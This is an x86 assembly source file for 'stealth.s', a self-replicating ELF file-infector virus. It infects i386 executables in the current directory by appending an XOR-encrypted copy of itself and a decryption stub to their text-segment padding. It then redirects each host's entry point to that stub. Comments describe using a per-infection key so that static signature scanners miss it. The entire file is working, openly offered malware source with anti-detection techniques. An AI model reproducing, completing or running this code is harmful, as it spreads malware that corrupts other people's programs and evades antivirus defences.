# ============================================================================
# stealth.s - encrypted ELF x86 appender virus
# ============================================================================
# Same appender as appender.s, but the copy planted inside each infected
# host is stored XOR-encrypted, so a static scanner can no longer find the
# 15-byte signature (the find_patch_point code / the exit pattern) in the
# infected file.
#
# Host padding layout:
#
#   +------------------+------------------------+
#   | decrypt stub     | ciphertext body        |
#   | (plaintext)      | (XOR'd with one key)    |
#   +------------------+------------------------+
#   ^ e_entry points here (the stub)
#
# At infection time (the appender):
#   1. scans its own plaintext body for the exit patch point -> exitoff
#   2. generates a key: low byte of time() ^ host mmap address
#   3. copies the stub verbatim into the padding
#   4. writes the key into the stub's key slot
#   5. copies the body byte-wise, XOR'd, substituting the seven exit-patch
#      bytes (bd <host entry> ff e5) while encrypting, so the decrypted
#      body already contains the jump back to the host
#   6. points e_entry at the stub
#
# At run time (the host):
#   the kernel jumps to the stub, which
#   1. mmap2's an anonymous RWX buffer and fills it with a plaintext copy
#      of the stub followed by the copy-decrypted body. Copy-decrypting to
#      a fresh buffer (instead of in place) is required twice over: the
#      padding lives in the host's read-only text segment, and the mapping
#      is file-backed - dirty pages would be written back and the file
#      would silently decrypt itself on disk. An anonymous mapping never
#      does. The stub copy matters too: a heap-resident virus needs the
#      stub bytes in memory to plant them into further victims.
#   2. jumps to body+5 ('main'), the same entry the plain appender uses
#      (entry = buffer + stub len + 5 skips the leading 'call vstart_addr')
#
# The stub deliberately sits before _vstart so the jmp trick's length
# measurement of the body ([_vstart, _vend)) is unchanged.
# ============================================================================

.section .text

# ----------------------------------------------------------------------------
# the decrypt stub - the only plaintext bytes left in an infected host
# ----------------------------------------------------------------------------
_stub:
    call stub_addr            # push the address of stub_addr (next insn)

stub_addr:
    pop  %ebp                 # ebp = stub_addr = _stub + 5 (position indep)
    push %ebp                 # save it across mmap2 (ebp is the fd argument)

    # mmap2(NULL, STUB_LEN + VLEN + 5, RWX, MAP_PRIVATE|MAP_ANONYMOUS, -1, 0)
    # i386 mmap2 args: ebx=addr ecx=len edx=prot esi=flags ebp=fd edi=off
    # the buffer holds BOTH a plaintext copy of the stub and the decrypted
    # body: a heap-resident copy of the virus needs the stub bytes in
    # memory so it can plant them into further victims (it would otherwise
    # read the stub at vstart - STUB_LEN, which is before the buffer).
    # note the +5: the jmp trick measures vend as the return address of
    # 'call vend_addr', so the body is [_vstart, _vend+5) and the trailing
    # call instruction itself is part of the encrypted payload
    mov  $192, %eax           # mmap2
    xor  %ebx, %ebx           # addr = NULL, let the kernel pick
    mov  $(stub_end - _stub + _vend + 5 - _vstart), %ecx   # len = stub + body
    mov  $7, %edx             # prot = RWX
    mov  $34, %esi            # flags = MAP_PRIVATE|MAP_ANONYMOUS
    mov  $-1, %ebp            # fd = -1 (ignored for anonymous mappings)
    xor  %edi, %edi           # offset = 0
    int  $0x80
    # on failure eax < 0 and we would copy into garbage; an anonymous
    # mapping of ~1.5k never fails in practice
    mov  %eax, %edi           # edi = dest

    # copy the whole stub [_stub, stub_end) verbatim to dest
    pop  %ecx                 # ecx = stub_addr
    sub  $5, %ecx             # ecx = _stub (include the leading call)
    mov  $(stub_end - _stub), %ebx
copy_stub_heap:
    movb (%ecx), %al
    movb %al, (%edi)
    inc  %ecx
    inc  %edi
    dec  %ebx
    jnz  copy_stub_heap
    # after the copy: ecx = stub_end == start of the file ciphertext,
    #               edi = dest + STUB_LEN == start of the body buffer

    # key slot is the last byte of the stub
    movzbl -1(%ecx), %edx     # edx = key byte

    # copy-decrypt the body: ciphertext in the file mapping -> heap.
    # in-place decryption is impossible: the padding lives in the host's
    # read-only text segment, and the mapping is file-backed, so dirty
    # pages would be written back and the file would silently decrypt
    # itself on disk. an anonymous buffer never does.
    mov  $(_vend + 5 - _vstart), %ebx   # counter = body length (incl. the call)
decrypt:
    movb (%ecx), %al          # ciphertext byte
    xorb %dl, %al             # XOR with the key
    movb %al, (%edi)          # store plaintext byte at dest
    inc  %ecx
    inc  %edi
    dec  %ebx
    jnz  decrypt

    # jump into the decrypted body: edi holds dest+STUB_LEN+VLEN+5, so step
    # back to dest and add STUB_LEN+5 - body+5 is 'main', the same entry
    # the unencrypted appender uses (the 'call vstart_addr' is skipped)
    sub  $(stub_end - _stub + _vend + 5 - _vstart), %edi
    add  $(stub_end - _stub + 5), %edi
    jmp  *%edi

# key slot: the appender overwrites this byte when it plants the stub
KEY:
    .byte 0
stub_end:

# ============================================================================
# the virus body: [_vstart, _vend) - copied (XOR'd) into each host
# ============================================================================
_vstart:
    call vstart_addr

.globl main
main:
    # print the infect message
    mov $4, %eax
    mov $0, %ebx
    # push the string 'infect\0' onto the stack in hex in reverse order
    pushl $0x000a7463 
    pushl $0x65666e69
    # use stack pointer as string address to write
    mov %esp, %ecx
    mov $7, %edx
    int $0x80

    # open current directory for file scan
    mov $5, %eax
    pushw $0x002e  # hex encoded '.'
    mov %esp, %ebx
    xor %ecx, %ecx
    movb $2, %dl
    int $0x80

    # space on stack for local vars (24 on stack + 12)
    # dirent, dirfd, diroff, hostfd, hostsz, mmap addr, vstart, vend and vlen
    sub $24, %esp
    # directory fd
    mov %eax, 4(%esp)
    # initialise dirent offset
    movl $0, 8(%esp)

    # allocate heap space for dirent
    movb $45, %al   
    xor %ebx, %ebx
    int $0x80
    addw $300, %ax
    xchg %eax, %ebx
    movb $45, %al
    int $0x80
    # addr on heap for dirent
    sub $300, %eax  
    mov %eax, (%esp)

filescan:
    # getdents
    mov $141, %eax
    mov 4(%esp), %ebx
    mov (%esp), %ecx
    mov $300, %edx
    int $0x80


    # no valid files left
    cmp $0, %eax
    jle exit

dirents:
    # dirent addr+offset
    mov (%esp), %ebx
    add 8(%esp), %ebx

    # no more dirent structs
    cmpw $0, 8(%ebx)
    je filescan
    # next dirent struct
    movw 8(%ebx), %ax
    addw %ax, 8(%esp)

openfile:
    # open file
    mov $5, %eax
    # filename in dirent
    add $10, %ebx
    # r/w mode
    mov $2, %ecx
    xor %edx, %edx
    int $0x80
    cmpb $0, %al
    jl dirents


    # mmap host
    call mmap
    # save fd for close
    mov %ebx, 12(%esp)
    # save filesz for unmap
    mov %ecx, 16(%esp)
    cmp $-1, %eax
    je exit

    # save addr
    mov %eax, 20(%esp)


    # use the jmp trick to get the virus length
    jmp _vstart

vstart_addr:
    pop %edi
    # account for the call instruction
    sub $5, %edi


    mov %edi, 24(%esp)


    jmp _vend

vend_addr:
    pop %esi


    mov %esi, 28(%esp)


    # virus len
    mov %esi, 32(%esp)
    sub %edi, 32(%esp)


    # check host is an elf exe with enough padding
    # the padding must fit the stub and the body
    mov 32(%esp), %edi
    add $(stub_end - _stub), %edi
    call isinfectable
    # padding offset
    cmp $0, %ebx
    je unmap

    # infect the host
    mov 24(%esp), %edi
    mov 28(%esp), %esi
    call infect

unmap:
    # msync
    mov 20(%esp), %ebx  # addr
    mov 16(%esp), %ecx  # len
    mov $4, %edx
    mov $144, %eax
    int $0x80


    # file size
    mov 16(%esp), %ecx
    mov 20(%esp), %ebx
    mov $91, %eax
    int $0x80


close_file:
    # closefile
    mov $6, %eax
    mov 12(%esp), %ebx
    int $0x80


    jmp dirents

exit:
    mov $6, %eax
    mov 4(%esp), %ebx
    int $0x80

    # clean up for the host
    add $36, %esp
    xor %eax, %eax
    xor %ebx, %ebx
    xor %ecx, %ecx
    xor %edx, %edx
    xor %edi, %edi
    xor %esi, %esi

    # only exit when the virus has not infected 
    # a host otherwise the exit call is patched 
    # to jump to host entry point
    movb $1, %al
    xor %ebx, %ebx
    int $0x80
    # space for patch point
    nop; nop; nop; nop; nop
mmap:
    # arguments:
    #  eax: fd to host
    # return:
    #  eax: 0 on fail mapped address on success
    #  ebx: fd to host
    #  ecx: file size

    push %eax
    # allocate space for stat struct
    mov $45, %eax   
    xor %ebx, %ebx
    int $0x80
    add $88, %eax
    xchg %eax, %ebx
    movb $45, %al 
    int $0x80
    sub $88, %eax
    mov %eax, %esi

    push %eax

    # find file size
    mov $108, %eax
    mov 4(%esp), %ebx

    # space for struct
    mov (%esp), %ecx
    int $0x80
    cmp $0, %eax
    jl mmap_fail

    # file size for lseek and mmap
    # st_size lives at offset 44 in the i386 stat struct
    # (offset 20 is st_nlink, which is 1 -> mmap len 0 -> fail)
    mov %ecx, %edx
    mov 44(%edx), %ecx
    # make sure file is not empty
    cmp $0, %ecx
    jle mmap_fail

    # lseek to end
    mov $19, %eax
    mov $2, %edx
    int $0x80
    cmp $0, %eax
    jl mmap_fail

    # mmap host 
    mov $192, %eax
    # fd
    mov %ebx, %edi
    xor %ebx, %ebx
    sub $0x1, %ecx
    mov $0x3, %edx
    mov $0x1, %esi
    xor %ebp, %ebp
    int $0x80
    cmp $-1, %eax
    je mmap_fail
    jmp mmap_succ

mmap_fail:
    mov $-1, %eax

mmap_succ:
    mov %edi, %ebx
    add $8, %esp
    ret

find_tphdr:
    # arguments
    #  eax: pointer mmap file
    # return
    #  ebx: pointer to text phdr (0 on fail)
    #  ecx: number of remaining phdrs

    # number of phdrs
    xor %ecx, %ecx
    movw 44(%eax), %cx
    # goto phdr
    mov %eax, %esi
    add 28(%eax), %esi

read_phdr:
    # no more phdrs remain
    cmpw $0, %cx
    jle tphdr_fail
    subw $1, %cx

    # check p_type is loadable
    cmpb $1, (%esi)
    jne next_phdr

    # finally check it is r_x mode
    # note: p_offset used to be 0 but modern linkers
    # page-align the text segment at 0x1000; the
    # vaddr - offset delta is still 0x08048000 so the
    # entry point trick and padding math still hold
    cmp $5, 24(%esi)
    jne next_phdr
    jmp tphdr_succ

next_phdr:
    # increment by phensize in the ehdr
    addw 42(%eax), %si
    jmp read_phdr

tphdr_fail:
    xor %ebx, %ebx
    ret

tphdr_succ:
    mov %esi, %ebx
    ret

isinfectable:
    # arguments
    #  eax: memory location of mapped file
    #  ebx: offset into file of text 
    #       section padding (0 if fail)
    #  edi: stub length + virus length
    #       (the padding must fit both)

    # check file for elf magic number
    cmpl $0x464c457f, (%eax)
    jne notinfectable

    # check e_type for executable flag so we 
    # don't infect object files and libraries
    cmpw $2, 16(%eax)
    jne notinfectable

    # check e_machine type is intel 386
    cmpw $3, 18(%eax)
    jne notinfectable

    # check elf version is current
    cmp $1, 20(%eax)
    jne notinfectable

    # add phdr offset to mmap address
    mov %eax, %esi
    add 28(%eax), %esi 
    # no phdrs
    cmp $0, 28(%eax)
    je notinfectable

    call find_tphdr
    cmp $0, %ecx
    je notinfectable

    # determine space at the end of the
    # text segment using vaddr and filesz
    mov 8(%ebx), %ecx   
    add 16(%ebx), %ecx
    mov $4095, %edx     
    and %ecx, %edx
    mov $4096, %ecx
    sub %edx, %ecx     

    # check padding will fit stub and virus
    cmp %edi, %ecx
    jle notinfectable

    # use p_offset and p_filesz to calc
    # offset to text section padding
    xor %ecx, %ecx
    addw 4(%ebx), %cx   
    addw 16(%ebx), %cx  
    mov %ecx, %ebx
    mov 8(%esi), %ecx
    ret

notinfectable:
    xor %ebx, %ebx
    ret

find_exitoff:
    # arguments
    #  edi: start of the body (vstart)
    #  esi: end of the body (vend)
    # return
    #  ebx: offset of the exit patch point from the body start
    #       (-1 on fail; can only fail on a body that is not ours)

    # the exit region of the body contains, in order:
    #   31 ff 31 f6     xor %edi,%edi ; xor %esi,%esi
    #   b0 01 31 db     mov $1,%al    ; xor %ebx,%ebx
    #   cd 80           int $0x80
    #   nop x5          patch space
    # the patcher overwrites 'cd 80' plus three nops with
    #   bd <host entry> ff e5   ==   mov $entry,%ebp ; jmp *%ebp
    # at exitoff+8, so scan for the first occurrence of the dword
    # pair 0xf631ff31 / 0xdb3101b0
    mov %edi, %eax           # eax = scan pointer

find_ep_scan:
    cmpl $0xf631ff31, (%eax)
    jne find_ep_next
    cmpl $0xdb3101b0, 4(%eax)
    jne find_ep_next
    # found: return the offset from the body start
    sub %edi, %eax
    mov %eax, %ebx
    ret

find_ep_next:
    inc %eax
    cmp %esi, %eax
    jb find_ep_scan
    # not found
    mov $-1, %ebx
    ret

infect:
    # arguments: 
    #  eax contains ptr to mmap memory host
    #  ebx offset to padding in host
    #  edi and esi are start and end addr
    # local variable space (32 bytes):
    #   0: virus end        4: virus start    8: virus len
    #  12: mmap addr       16: padding addr   20: padding offset
    #  24: exitoff         28: key (low byte)
    # (24(%ebp) and beyond belong to main's frame: 24(%ebp) is the
    #  mmap address, used to reach the elf header)
    mov %esp, %ebp
    sub $32, %esp

    # virus end addr
    mov %esi, (%esp)
    # virus start addr
    mov %edi, 4(%esp)
    # virus length
    mov %esi, 8(%esp)
    sub %edi, 8(%esp)
    # mmap addr
    mov %eax, 12(%esp)
    # location of padding in host
    mov %ebx, 20(%esp)
    add %ebx, %eax
    mov %eax, 16(%esp)

    # --- 1. find the exit patch point in our own plaintext body ---
    # this has to happen before the copy: once the body is encrypted
    # the pattern only exists as ciphertext
    mov 4(%esp), %edi
    mov (%esp), %esi
    call find_exitoff
    mov %ebx, 24(%esp)

    # --- 2. generate the key: low byte of time() ^ host mmap addr ---
    # the clock differs between runs, the mmap address differs per
    # mapping (and with ASLR per process), so every infection gets a
    # different key and therefore different ciphertext
    mov $13, %eax            # time
    xor %ebx, %ebx           # tloc = NULL
    int $0x80
    xor 12(%esp), %eax
    movb %al, 28(%esp)       # stash the key byte

    # --- 3. copy the stub verbatim (plaintext) into the padding ---
    # src = vstart + (_stub - _vstart)  (the stub sits before the body)
    mov 4(%esp), %ecx
    add $(_stub - _vstart), %ecx
    mov 16(%esp), %esi
    mov $(stub_end - _stub), %ebx
copy_stub:
    movb (%ecx), %al
    movb %al, (%esi)
    inc %ecx
    inc %esi
    dec %ebx
    jnz copy_stub

    # --- 4. write the key into the stub's key slot ---
    mov 16(%esp), %esi
    add $(KEY - _stub), %esi
    movzbl 28(%esp), %eax
    movb %al, (%esi)

    # --- 5. copy the body, encrypted ---
    # phase A: bytes [0, exitoff+8)           XOR'd with the key
    # phase B: the 7 exit-patch bytes at exitoff+8   substituted
    # phase C: bytes [exitoff+15, vlen)       XOR'd with the key

    # phase A
    mov 4(%esp), %ecx        # src = vstart
    mov 16(%esp), %esi       # dst = padding addr
    add $(stub_end - _stub), %esi   # ... + stub len (ciphertext follows the stub)
    mov 24(%esp), %ebx
    add $8, %ebx             # count = exitoff + 8
    movzbl 28(%esp), %edx    # key
copy_body:
    movb (%ecx), %al
    xorb %dl, %al
    movb %al, (%esi)
    inc %ecx
    inc %esi
    dec %ebx
    jnz copy_body

    # phase B: the exit patch. the decrypted body must jump to the
    # host's original entry once the scan finishes. the appender
    # knows the entry (it is about to overwrite e_entry anyway) and
    # writes the patched bytes straight into the ciphertext, so the
    # stub needs no patching logic of its own:
    #   bd <host entry> ff e5  ==  mov $entry,%ebp ; jmp *%ebp
    mov 24(%ebp), %edx       # mmap addr == elf header
    mov 24(%edx), %ecx       # host original entry point
    mov 16(%esp), %esi       # padding addr
    add $(stub_end - _stub), %esi   # + stub len
    add 24(%esp), %esi       # + exitoff
    add $8, %esi             # + 8 -> exit patch point
    push %ecx                # park the entry for byte-wise extraction
    movzbl 32(%esp), %edx    # key (locals shifted +4 by the push)
    movb $0xbd, %al
    xorb %dl, %al
    movb %al, (%esi)
    movb 0(%esp), %al        # entry byte 0
    xorb %dl, %al
    movb %al, 1(%esi)
    movb 1(%esp), %al        # entry byte 1
    xorb %dl, %al
    movb %al, 2(%esi)
    movb 2(%esp), %al        # entry byte 2
    xorb %dl, %al
    movb %al, 3(%esi)
    movb 3(%esp), %al        # entry byte 3
    xorb %dl, %al
    movb %al, 4(%esi)
    movb $0xff, %al          # ff e5: jmp *%ebp
    xorb %dl, %al
    movb %al, 5(%esi)
    movb $0xe5, %al
    xorb %dl, %al
    movb %al, 6(%esi)
    pop %ecx                 # restore the entry

    # phase C: the tail after the patch region
    mov 8(%esp), %ebx        # vlen
    sub 24(%esp), %ebx       # - exitoff
    sub $15, %ebx            # - patch region (8 + 7 bytes)
    mov 4(%esp), %ecx        # src = vstart
    add 24(%esp), %ecx
    add $15, %ecx
    mov 16(%esp), %esi       # dst = padding addr
    add $(stub_end - _stub), %esi   # + stub len
    add 24(%esp), %esi       # + exitoff
    add $15, %esi
    movzbl 28(%esp), %edx    # key
copy_tail:
    movb (%ecx), %al
    xorb %dl, %al
    movb %al, (%esi)
    inc %ecx
    inc %esi
    dec %ebx
    jnz copy_tail

    # --- 6. overwrite the host entry point with the stub ---
    # stub vaddr = 0x08048000 + padding offset (the text segment's
    # vaddr - p_offset delta). no +5 this time: the stub itself is
    # the entry point
    mov 24(%ebp), %edx       # mmap addr == elf header
    mov 24(%edx), %ecx       # host original entry point
    mov 20(%esp), %ebx       # padding offset
    add $0x08048000, %ebx
    mov %ebx, 24(%edx)       # e_entry = stub

    # --- 7. update filesz and memsz of the text phdr ---
    mov 12(%esp), %eax
    call find_tphdr
    cmp $0, %ebx

end_tphdr:
    je end_infect
    mov 8(%esp), %edx        # vlen
    add $(stub_end - _stub), %edx   # + stub length
    add %edx, 16(%ebx)       # p_filesz
    add %edx, 20(%ebx)       # p_memsz

end_infect:
    mov %ebp, %esp
    ret

_vend:
    call vend_addr
